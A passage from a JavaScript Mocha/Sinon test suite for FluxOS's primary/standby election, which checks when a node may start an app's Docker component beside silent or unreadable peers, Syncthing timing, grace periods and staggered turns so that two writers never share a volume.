      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');
      syncthingStatusStub.resolves({ startTime: '2026-09-25T14:00:30Z' });

      await runPass();

      expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    // syncthing rounds both times down to the second, so a connection that closed
    // as the previous syncthing stopped reads the same second as this one's start.
    it('will not start beside a silent peer whose connection closed in the second this node\'s syncthing started', async () => {
      const appName = 'samesecondapp';
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');
      syncthingStatusStub.resolves({ startTime: '2026-09-25T14:00:00Z' });

      await runPass();

      expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('starts beside a silent peer whose connection closed the second after this node\'s syncthing started', async () => {
      const appName = 'nextsecondapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');
      syncthingStatusStub.resolves({ startTime: '2026-09-25T13:59:59Z' });

      await runPass();

      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
    });

    // A syncthing that started after a peer's connection closed has no closing
    // of its own to read; the peer counts as gone once it has stayed away for
    // the grace, measured on this FluxOS's own clock from when it first read
    // that syncthing.
    describe('a silent peer this node\'s syncthing has not seen since it started', () => {
      const PEER = '192.168.1.90:16127';
      let monotonicNow;

      beforeEach(() => {
        monotonicNow = sinon.stub(performance, 'now').returns(1000);
      });

      const restartedAfterThePeerClosed = (appName, startTime, options) => {
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const runPass = electionFixture(appName, [PEER]);
        serviceHelperStub.resolves(fdmNoPrimary());
        peerSyncthingSays(PEER, 'unknown', options);
        syncthingStatusStub.resolves({ startTime });
        return runPass;
      };

      it('starts once the peer has not reconnected for longer than the grace', async () => {
        const logInfo = sinon.stub(log, 'info');
        const runPass = restartedAfterThePeerClosed('gracepassedapp', '2026-09-25T14:00:30Z');

        await runPass();
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);

        monotonicNow.returns(1000 + RECONNECT_GRACE_MS + 1);
        await runPass();
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      });

      it('will not start while the grace has not passed', async () => {
        const logInfo = sinon.stub(log, 'info');
        const runPass = restartedAfterThePeerClosed('graceheldapp', '2026-09-25T14:01:30Z');

        await runPass();
        monotonicNow.returns(1000 + RECONNECT_GRACE_MS);
        await runPass();

        expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(2);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      });

      it('counts the grace from when this FluxOS first read the syncthing, not from its start time', async () => {
        const logInfo = sinon.stub(log, 'info');
        monotonicNow.returns(1000 + 10 * RECONNECT_GRACE_MS);
        const runPass = restartedAfterThePeerClosed('gracefromfirstreadapp', '2026-09-25T14:02:30Z');

        await runPass();

        expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(1);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      });

      it('starts the grace again when syncthing restarts again', async () => {
        const logInfo = sinon.stub(log, 'info');
        const runPass = restartedAfterThePeerClosed('gracerestartedapp', '2026-09-25T14:03:30Z');

        await runPass();
        monotonicNow.returns(1000 + RECONNECT_GRACE_MS + 1);
        syncthingStatusStub.resolves({ startTime: '2026-09-25T14:09:30Z' });
        await runPass();

        expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(2);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      });

      it('will not start beside a peer this node\'s syncthing was never connected to, however long it waits', async () => {
        const logInfo = sinon.stub(log, 'info');
        const runPass = restartedAfterThePeerClosed('gracenevermetapp', '2026-09-25T14:04:30Z', { everConnected: false });

        await runPass();
        monotonicNow.returns(1000 + 10 * RECONNECT_GRACE_MS);
        await runPass();

        expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(2);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      });
    });

    it('will not start beside a silent peer when this node cannot read when its syncthing started', async () => {
      const appName = 'statusunreadableapp';
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');
      syncthingStatusStub.rejects(new Error('syncthing did not answer'));

      await runPass();

      expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('will not start beside a silent peer when this node cannot read whether its syncthing paused it', async () => {
      const appName = 'devicesunreadableapp';
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');
      syncthingDevicesStub.rejects(new Error('syncthing did not answer'));

      await runPass();

      expect(linesMatching(logInfo, 'has never been connected to it or cannot be asked')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('will not start beside a silent peer when this node cannot read whether its syncthing ever saw it', async () => {
      const appName = 'statsunreadableapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');
      syncthingDeviceStatsStub.rejects(new Error('syncthing busy'));

      await runPass();

      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('will not start when a silent peer\'s connection is gone but this node cannot see the fleet either', async () => {
      // A dead peer and a live peer on the far side of a split this node is the
      // small end of look identical from here - in both, the peer is silent and its
      // sync connection has dropped. The proportional floor is the only thing that
      // separates them, and below it the peer is very likely still serving.
      const appName = 'isolatedselfapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      peerSyncthingSays('192.168.1.90:16127', 'unknown');
      const fluxCommunication = require('../../ZelBack/src/services/fluxCommunication');
      fluxCommunication.peerResponsiveness.returns({ responding: 1, total: 8 });

      await runPass();

      expect(linesMatching(logInfo, 'cannot see the fleet either')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('will not start beside a peer that answered with an error status', async () => {
      // A peer that answered anything is alive, and "cannot say" is not "is not
      // running it". The evidence path must not be reached at all here: a live peer
      // whose sync connection happens to be down would otherwise read as free.
      const appName = 'erroringpeerapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.rejects(Object.assign(new Error('Request failed with status code 500'), { response: { status: 500 } }));
      peerSyncthingSays('192.168.1.90:16127', 'unknown');

      await runPass();

      expect(linesMatching(logInfo, 'alive, and cannot be ruled out')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'the app is free there')).to.have.lengthOf(0);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('holds the start on one unreadable peer even when every other peer answers', async () => {
      // Peers answering "not me" say nothing about the one that did not answer.
      // Folding the set as "some peer is free" rather than "every peer was ruled
      // out" is how a single blind spot becomes a start.
      const appName = 'onedarkpeerapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127', '192.168.1.91:16127', '192.168.1.92:16127'],
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(async (url) => (url.includes('192.168.1.92')
        ? Promise.reject(new Error('peer unreachable'))
        : peerAnswers({ held: [] })(url)));

      await runPass();

      expect(linesMatching(logInfo, 'could not be ruled out')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('holds a due schedule rather than dropping it when a peer cannot be read', async () => {
      // The two ways of not starting are not the same. A peer that IS running it
      // settles the question, and the schedule is spent. A peer this node could
      // not read settles nothing - dropping the schedule there
      // sends this node back through a fresh index * 3min wait for a peer it may be
      // able to read on the very next pass.
      const appName = 'holdscheduleapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127'],
        { selfRunningSince: '2026-01-01T00:02:00.000Z' },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      // Only Date is faked: the schedule is compared against Date.now(), and faking
      // the timer functions as well would take the probe's own cancel timers with it.
      const clock = sinon.useFakeTimers({ now: Date.now(), toFake: ['Date'] });

      // Pass 1: index 1 behind an answering peer, so this node schedules its stagger.
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      await runPass();
      expect(linesMatching(logInfo, 'scheduling app')).to.have.lengthOf(1);

      // Pass 2: the schedule is due, and now the peer cannot be read.
      clock.tick(3 * 60 * 1000);
      logInfo.resetHistory();
      axiosGetStub.resetBehavior();
      axiosGetStub.rejects(new Error('peer unreachable'));
      await runPass();
      expect(linesMatching(logInfo, 'holding the scheduled start')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);

      // Pass 3 discriminates: the schedule is still there and still due, so this pass
      // re-probes immediately. Had it been dropped, this node would be scheduling a
      // fresh stagger instead.
      logInfo.resetHistory();
      await runPass();
      expect(linesMatching(logInfo, 'holding the scheduled start')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'scheduling app')).to.have.lengthOf(0);
    });

    it('asks every peer when a booked turn comes due at index 0, instead of asking nobody', async () => {
      // A turn booked further down the order can come due at index 0: a remembered
      // primary (so the index-0 branch is skipped), a booked turn (so the
      // previous-primary branch, which requires none, is skipped), and index 0 by
      // the time the turn is due. The
      // turn is booked at index >= 2 and index is re-derived from the location list
      // every pass, so the instances ahead ageing out is all it takes.
      //
      // What makes it harmful is FDM's registration lag: for ~110s after a node
      // starts, FDM still reports no primary. A less-senior node can be live and
      // invisible throughout, and starting beside it puts two writers on the volume.
      const appName = 'duestagger0app';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      // Index 2: behind two peers, and far enough back to book a turn rather than
      // start at once (at index 1 the wait computes to zero).
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127', '192.168.1.91:16127'],
        { selfRunningSince: '2026-01-01T00:03:00.000Z' },
      );
      const clock = sinon.useFakeTimers({ now: Date.now(), toFake: ['Date'] });

      // Pass 1: FDM names a primary, so this node remembers one. Nothing else happens
      // - it is a standby with no container.
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });
      await runPass();

      // Pass 2: the primary is gone from FDM. The previous-primary branch probes it,
      // finds it free, and books this node's turn one place back.
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      await runPass();
      expect(linesMatching(logInfo, 'will start docker app')).to.have.lengthOf(1);

      // Both instances ahead of this one age out of the location list. This node is
      // now index 0 and still holds the turn it booked at index 2.
      registryManagerStub.resolves([
        { name: appName, ip: '192.168.1.5:16127', runningSince: '2026-01-01T00:03:00.000Z' },
        { name: appName, ip: '192.168.1.92:16127', runningSince: '2026-01-01T00:04:00.000Z' },
      ]);

      // The turn comes due, and a LESS senior node is running the component - the
      // FDM-lag window. Only a probe can see it; FDM still says there is no primary.
      clock.tick(config.fluxapps.masterSlaveStaggerMs);
      logInfo.resetHistory();
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));
      await runPass();

      expect(linesMatching(logInfo, 'is held on peer node')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('starts on its due turn when no peer holds the component', async () => {
      const appName = 'duestagger1app';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127'],
        { selfRunningSince: '2026-01-01T00:02:00.000Z' },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      const clock = sinon.useFakeTimers({ now: Date.now(), toFake: ['Date'] });

      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      await runPass();
      expect(linesMatching(logInfo, 'scheduling app')).to.have.lengthOf(1);

      clock.tick(config.fluxapps.masterSlaveStaggerMs);
      logInfo.resetHistory();
      axiosGetStub.resetBehavior();
      // The peer is free, so this node takes the primary.
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      await runPass();

      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
    });

    // A turn counts from the pass that finds the component free, so every standby
    // counts from the holder stopping and the order decides who comes due first.
    it('books its turn only once no holder runs the component, counted from that pass', async () => {
      const appName = 'bookonfreeapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const count = sinon.spy(fluxEventBus, 'count');
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127'],
        { selfRunningSince: '2026-01-01T00:02:00.000Z' },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      const clock = sinon.useFakeTimers({ now: Date.now(), toFake: ['Date'] });
      const stagger = config.fluxapps.masterSlaveStaggerMs;

      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));
      await runPass();
      clock.tick(3 * stagger);
      await runPass();
      expect(linesMatching(logInfo, 'masterSlaveApps: scheduling app'), 'booked while the holder runs it').to.have.lengthOf(0);
      expect(linesMatching(logInfo, 'not scheduling app')).to.have.lengthOf(2);
      sinon.assert.neverCalledWith(count, 'masterSlave:decision', appName, 'staggerBooked');

      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      logInfo.resetHistory();
      const freedAt = Date.now();
      await runPass();
      const booked = linesMatching(logInfo, 'masterSlaveApps: scheduling app');
      expect(booked).to.have.lengthOf(1);
      expect(Number(/to start at (\d+)/.exec(booked[0])[1]), 'the turn counts from the pass that found it free')
        .to.equal(freedAt + stagger);
      sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'staggerBooked');

      clock.tick(stagger - 1);
      logInfo.resetHistory();
      await runPass();
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      clock.tick(1);
      await runPass();
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      clock.restore();
    });

    it('keeps its booked turn when an operation has taken the app since the pass began, and starts once the app is let go', async () => {
      const appName = 'bookheldapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const count = sinon.spy(fluxEventBus, 'count');
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127'],
        { selfRunningSince: '2026-01-01T00:02:00.000Z' },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      const clock = sinon.useFakeTimers({ now: Date.now(), toFake: ['Date'] });
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      await runPass();
      expect(linesMatching(logInfo, 'masterSlaveApps: scheduling app'), 'fixture: the turn is booked').to.have.lengthOf(1);
      clock.tick(config.fluxapps.masterSlaveStaggerMs);

      let token = null;
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(async (url) => {
        token = token ?? operationRegistry.acquire(appName, 'redeploy', 'test');
        return peerAnswers({ held: [] })(url);
      });
      logInfo.resetHistory();
      await runPass();
      expect(token, 'fixture: the redeploy took the app during the pass').to.not.equal(null);
      sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'startHeldForOperation');
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);

      operationRegistry.release(appName, token);
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      await runPass();
      expect(linesMatching(logInfo, 'masterSlaveApps: scheduling app'), 'the turn was booked again').to.have.lengthOf(0);
      expect(linesMatching(logInfo, 'that was scheduled to start at')).to.have.lengthOf(1);
      clock.restore();
    });

    it('does not book its turn while a holder cannot be ruled out', async () => {
      const appName = 'bookunknownapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127'],
        { selfRunningSince: '2026-01-01T00:02:00.000Z' },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.rejects(Object.assign(new Error('Request failed with status code 500'), { response: { status: 500 } }));
      peerSyncthingSays('192.168.1.90:16127', 'unknown');

      await runPass();

      expect(linesMatching(logInfo, 'not scheduling app')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'not scheduling app')[0]).to.include('could not be ruled out');
      expect(linesMatching(logInfo, 'masterSlaveApps: scheduling app')).to.have.lengthOf(0);
    });

    // A node further down the order can start first: its turn was booked before
    // the node ahead of it was released, so it comes due first, and nobody ahead
    // of it holds the component then. When the released node's own turn comes, the
    // node below it is the one running. This node sits at index 1 with a peer on
    // either side, and only the one BELOW it holds the component.
    it('does not start on a due stagger while a node further down the order holds it', async () => {
      const appName = 'duestaggerscopeapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127', '192.168.1.91:16127'],
        { selfRunningSince: '2026-01-01T00:01:30.000Z' },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      const clock = sinon.useFakeTimers({ now: Date.now(), toFake: ['Date'] });

      // Ordered by runningSince: .90 (00:01) is index 0, this node (00:01:30) is
      // index 1, .91 (00:02) is index 2, and .91 holds the component.
      const answerByPeer = (url) => {
        if (url.includes('/apps/heldcomponents')) {
          const held = url.includes('192.168.1.91') ? [`flux${appName}`] : [];
          return Promise.resolve({ data: { data: held } });
        }
        return Promise.resolve({ data: { data: [] } });
      };

      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(answerByPeer);
      await runPass();
      expect(linesMatching(logInfo, 'scheduling app')).to.have.lengthOf(1);

      clock.tick(config.fluxapps.masterSlaveStaggerMs);
      logInfo.resetHistory();
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(answerByPeer);
      await runPass();

      expect(linesMatching(logInfo, 'is held on peer node')).to.have.lengthOf(1);
      expect(
        linesMatching(logInfo, 'starting docker component'),
        'started beside the node further down the order - two writers on the shared volume',
      ).to.have.lengthOf(0);
      clock.restore();
    });

    // Directly behind a primary FDM has dropped, a node's turn is due at once. The
    // node further down may already have taken the component, so it is asked too.
    // A standby whose folder came back paused asks every other holder whether it
    // runs the component, as the folder monitor does, and the node FDM names as
    // well - each at the address its location record gives. FDM lags a move, so
    // the node it names may not be the one running it.
    it('lets a standby\'s paused folder ask every other holder, not only the node FDM names', async () => {
      const appName = 'fdmholderapp';
      sinon.stub(log, 'info');
      const hold = sinon.stub(primaryRole, 'holdAsStandby').resolves();
      const runPass = electionFixture(appName, ['192.168.1.90:16137', '192.168.1.91:16127']);
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });

      await runPass();

      sinon.assert.calledOnce(hold);
      const { othersHold } = hold.firstCall.args[2];
      axiosGetStub.resetBehavior();
      // The node FDM names holds nothing; the other holder runs it.
      axiosGetStub.callsFake((url) => Promise.resolve({ data: { data: url.includes('192.168.1.91') ? [`flux${appName}`] : [] } }));
      expect(await othersHold()).to.equal('running');
      expect(axiosGetStub.getCalls().map((call) => call.args[0]).sort()).to.deep.equal([
        'http://192.168.1.90:16137/apps/heldcomponents',
        'http://192.168.1.91:16127/apps/heldcomponents',
      ]);
    });

    it('does not take over from a departed primary while a node further down the order holds it', async () => {
      const appName = 'takeoverbelowapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      // Order: .90 (00:01) index 0, this node (00:01:30) index 1, .91 (00:02) index 2.
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127', '192.168.1.91:16127'],
        { selfRunningSince: '2026-01-01T00:01:30.000Z' },
      );

      // Pass 1: FDM names .90, so this node remembers it as primary.
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });
      await runPass();

      // Pass 2: FDM names nobody. .90 has stopped, and .91 holds the component.
      serviceHelperStub.resolves(fdmNoPrimary());
      logInfo.resetHistory();
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(async (url) => (url.includes('192.168.1.91')
        ? peerAnswers({ held: [`flux${appName}`] })(url)
        : peerAnswers({ held: [] })(url)));
      await runPass();

      expect(linesMatching(logInfo, 'is held on peer node')).to.have.lengthOf(1);
      expect(
        linesMatching(logInfo, 'starting docker component'),
        'took over beside the node further down the order - two writers on the shared volume',
      ).to.have.lengthOf(0);
    });

    // index is re-derived from the location list on every pass, so a node that
    // booked a stagger can find itself ABSENT from that list when its turn comes
    // - the instances ahead aged out, or its own row lapsed. It still asks every
    // holder the list names before it starts.
    it('asks every holder rather than starting blind when this node has left the location list', async () => {
      const appName = 'droppedoutapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127', '192.168.1.91:16127'],
        { selfRunningSince: '2026-01-01T00:03:00.000Z' },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      const clock = sinon.useFakeTimers({ now: Date.now(), toFake: ['Date'] });

      // Pass 1: this node is index 2 and books its stagger.
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      await runPass();
      expect(linesMatching(logInfo, 'scheduling app')).to.have.lengthOf(1);

      // The turn arrives, and by now this node is no longer in the list at all.
      clock.tick(config.fluxapps.masterSlaveStaggerMs * 3);
      registryManagerStub.resolves([
        { name: appName, ip: '192.168.1.90:16127', runningSince: '2026-01-01T00:01:00.000Z' },
        { name: appName, ip: '192.168.1.91:16127', runningSince: '2026-01-01T00:02:00.000Z' },
      ]);
      logInfo.resetHistory();
      axiosGetStub.resetBehavior();
      // A peer IS running it.
      axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));
      await runPass();

      expect(
        linesMatching(logInfo, 'starting docker component'),
        'started without asking anyone - a second writer on the shared volume',
      ).to.have.lengthOf(0);
      clock.restore();
    });

    // A pass that cannot start the component yet is a decision like any other, and
    // a harness suite counts it to tell a standby still syncing from one holding.
    // Every start counts 'started', so a suite reads passes counted from an event
    // with no new start as that many decisions not to start. Counted whatever the
    // pass decides, an operator-stopped component included.
    it('counts every pass over a g: component, whatever it decides', async () => {
      const appName = 'evaluatedapp';
      const operatorStopped = sinon.stub(appsRuntimeState, 'operatorStopState').resolves(LOCKED);
      const count = sinon.stub(fluxEventBus, 'count');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      serviceHelperStub.resolves(fdmNoPrimary());

      await runPass();
      operatorStopped.resolves(UNLOCKED);
      await runPass();

      expect(count.withArgs('masterSlave:decision', appName, 'evaluated').callCount).to.equal(2);
      sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'operatorStopped');
    });

    it('counts a pass that finds the folder not ready yet', async () => {
      const appName = 'notreadyapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const count = sinon.stub(fluxEventBus, 'count');
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127'],
        { receiveOnlyCache: new Map([[`flux${appName}`, { restarted: false }]]) },
      );
      syncthingServiceStub.resolves([{ path: `/root/.flux/ZelApps/flux${appName}`, type: 'receiveonly' }]);
      serviceHelperStub.resolves(fdmNoPrimary());

      await runPass();

      sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'notReady');
      sinon.assert.neverCalledWith(count, 'masterSlave:decision', appName, 'staggerBooked');
    });

    describe('a node whose container of the app is gone', () => {
      const GONE = { reachable: true, exists: false, running: false, exitCode: null };
      let promote;

      beforeEach(() => {
        promote = sinon.stub(primaryRole, 'promote').returns(true);
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      });

      [
        ['while FDM names none', 'gonenoprimary', () => fdmNoPrimary()],
        ['when FDM names it', 'gonenamedprimary', () => ({ data: { status: 'success', data: { ips: ['192.168.1.5'] } } })],
      ].forEach(([when, appName, fdmAnswer]) => {
        it(`does not become its primary ${when}, and does once the container is back`, async () => {
          const runPass = electionFixture(appName);
          serviceHelperStub.resolves(fdmAnswer());
          dockerActualStub.resolves(GONE);

          await runPass();
          sinon.assert.notCalled(promote);

          dockerActualStub.resolves({ ...GONE, exists: true });
          await runPass();
          sinon.assert.calledOnceWithExactly(promote, appName, `flux${appName}`);
        });
      });
    });

    describe('an app a component of which cannot run here', () => {
      const APP = 'unbuiltapp';
      const DB = `db_${APP}`;
      const WEB = `web_${APP}`;
      const SELF = '192.168.1.5:16127';
      const PEER = '192.168.1.90:16127';
      const OTHER = '192.168.1.91:16137';
      const CACHE = `cache_${APP}`;
      const REASON = 'the app cannot run in full here';
      let setDesired;
      let publish;
      let committed;
      let cannotRun;
      let locks;
      let missing;
      // What each holder signs that it could start, and holds in full, by address.
      let startable;
      let whole;
      // What this node's syncthing has, and is connected to.
      let folders;
      let paused;
      let connected;

      const namesNode = (ip) => ({ data: { status: 'success', data: { ips: [ip] } } });
      const runPass = () => advancedWorkflows.masterSlaveApps(globalState, sinon.stub().resolves({
        status: 'success',
        data: [{
          name: APP,
          version: 8,
          compose: [{ name: 'cache', containerData: '/c' }, { name: 'db', containerData: 'g:/d' }, { name: 'web', containerData: 'g:/w' }],
        }],
      }), https);
      const stoodDown = (holder = PEER, cannot = cannotRun) => {
        expect(setDesired.args).to.deep.equal([[DB, 'stopped', REASON], [WEB, 'stopped', REASON]]);
        sinon.assert.calledWith(publish, 'masterSlave:handedOver', { appName: APP, cannotRun: cannot, holder });
      };

      beforeEach(() => {
        committed = [DB, WEB];
        cannotRun = [{ identifier: WEB, reason: 'container_not_rebuilt' }];
        locks = {};
        missing = [WEB];
        startable = { [PEER]: { [`flux${DB}`]: true, [`flux${WEB}`]: false }, [OTHER]: {} };
        folders = [`flux${DB}`, `flux${WEB}`];
        paused = [];
        connected = new Set(['P', 'O']);
        whole = { [PEER]: [`flux${DB}`, `flux${WEB}`], [OTHER]: [] };
        serviceHelperStub.resolves(fdmNoPrimary());
        fluxNetworkHelperStub.resolves(SELF);
        dockerServiceStub.callsFake((identifier) => `flux${identifier}`);
        registryManagerStub.resolves([SELF, PEER, OTHER].map((ip, n) => ({ name: APP, ip, runningSince: `2026-01-01T00:0${n}:00.000Z` })));
        syncthingServiceStub.callsFake(async () => folders.map((id) => ({
          id, path: `/apps/${id}`, type: 'receiveonly', paused: paused.includes(id),
        })));
        sinon.stub(syncthingService, 'connectedDeviceIds').callsFake(async () => connected);
        syncthingDevicesStub.resolves([{ deviceID: 'P', name: PEER }, { deviceID: 'O', name: OTHER }]);
        dockerActualStub.callsFake(async (identifier) => ({
          reachable: true, exists: !missing.includes(identifier), running: !missing.includes(identifier),
        }));
        peerIdentityService.askSigned.callsFake(async (ip) => ({
          verdict: peerIdentityService.IdentityVerdict.VERIFIED, answer: { held: [], decided: [], startable: startable[ip] },
        }));
        sinon.stub(syncthingFolderStateMachine, 'findSyncedPeer').callsFake(async (folder, { exclude }) => (
          [[PEER, 'P'], [OTHER, 'O']].some(([ip, device]) => whole[ip].includes(folder) && !exclude.has(device)) ? { deviceID: 'x' } : null));
        sinon.stub(syncthingFolderStateMachine, 'folderHoldsNothing').resolves(false);
        sinon.stub(appsRuntimeState, 'operatorStopState').callsFake(async (identifier) => locks[identifier] ?? UNLOCKED);
        sinon.stub(runnableHere, 'readCannotRunHere').callsFake(async () => () => cannotRun);
        sinon.stub(appReconciler, 'committedIdentifiers').callsFake(() => committed);
        sinon.stub(appReconciler, 'hasControllerOpinion').returns(true);
        setDesired = sinon.stub(appReconciler, 'setControllerDesired');
        publish = sinon.stub(fluxEventBus, 'publish');
        sinon.stub(primaryRole, 'promote').returns(true);
        sinon.stub(primaryRole, 'holdAsPrimary').resolves();
        sinon.stub(primaryRole, 'demoteForSafety').resolves({ status: 'success' });
        sinon.stub(primaryRole, 'pauseForVolumeAway').resolves({ status: 'success' });
